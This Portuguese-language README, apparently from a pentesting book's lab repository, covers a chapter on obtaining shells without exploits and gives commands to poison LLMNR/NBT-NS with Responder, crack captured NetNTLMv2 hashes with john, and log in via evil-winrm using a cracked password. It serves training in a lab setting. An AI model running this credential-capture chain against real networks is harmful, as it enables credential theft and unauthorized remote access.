# Capítulo 17 — Obtendo shells sem exploits

## Arquivos

| Arquivo | Lab | Descrição |
| --- | --- | --- |
| `lab16-wordlist.txt` | 17-1 | Wordlist curta do laboratório de quebra do hash NetNTLMv2 |

A wordlist também é gerada por `../ch07/cloudsetup/build.sh`
(`dist/lab16-wordlist.txt`).

## Ambiente

- Kali com `responder`, `john` (jumbo) e `evil-winrm`;
- alvo Windows com tarefa agendada apontando para um compartilhamento
  inexistente (simula o envenenamento LLMNR/NBT-NS em rede de nuvem).

## Uso

```bash
sudo responder -I eth0 -w -f
# deixe a tarefa agendada disparar; depois Ctrl-C
cd /usr/share/responder/logs
john --format=netntlmv2 --wordlist=/caminho/lab16-wordlist.txt DumpNTLMv2.txt
evil-winrm -i 10.0.0.70 -u target -p 'Winter2021!'
```

## Observações

- Em redes com LLMNR/NBT-NS desabilitados, Responder não captura nada.
- O hash capturado é `NTLMv2` (hash netntlmv2); `pass-the-hash` não funciona
  com esse formato — só quebra offline ou relay (não coberto aqui).

## Problemas comuns

| Sintoma | Causa | Solução |
| --- | --- | --- |
| Responder sem resposta | LLMNR desligado | confirme `gpedit`/registro do alvo | 
| John não reconhece o formato | john simples | instale `john-data`/jumbo |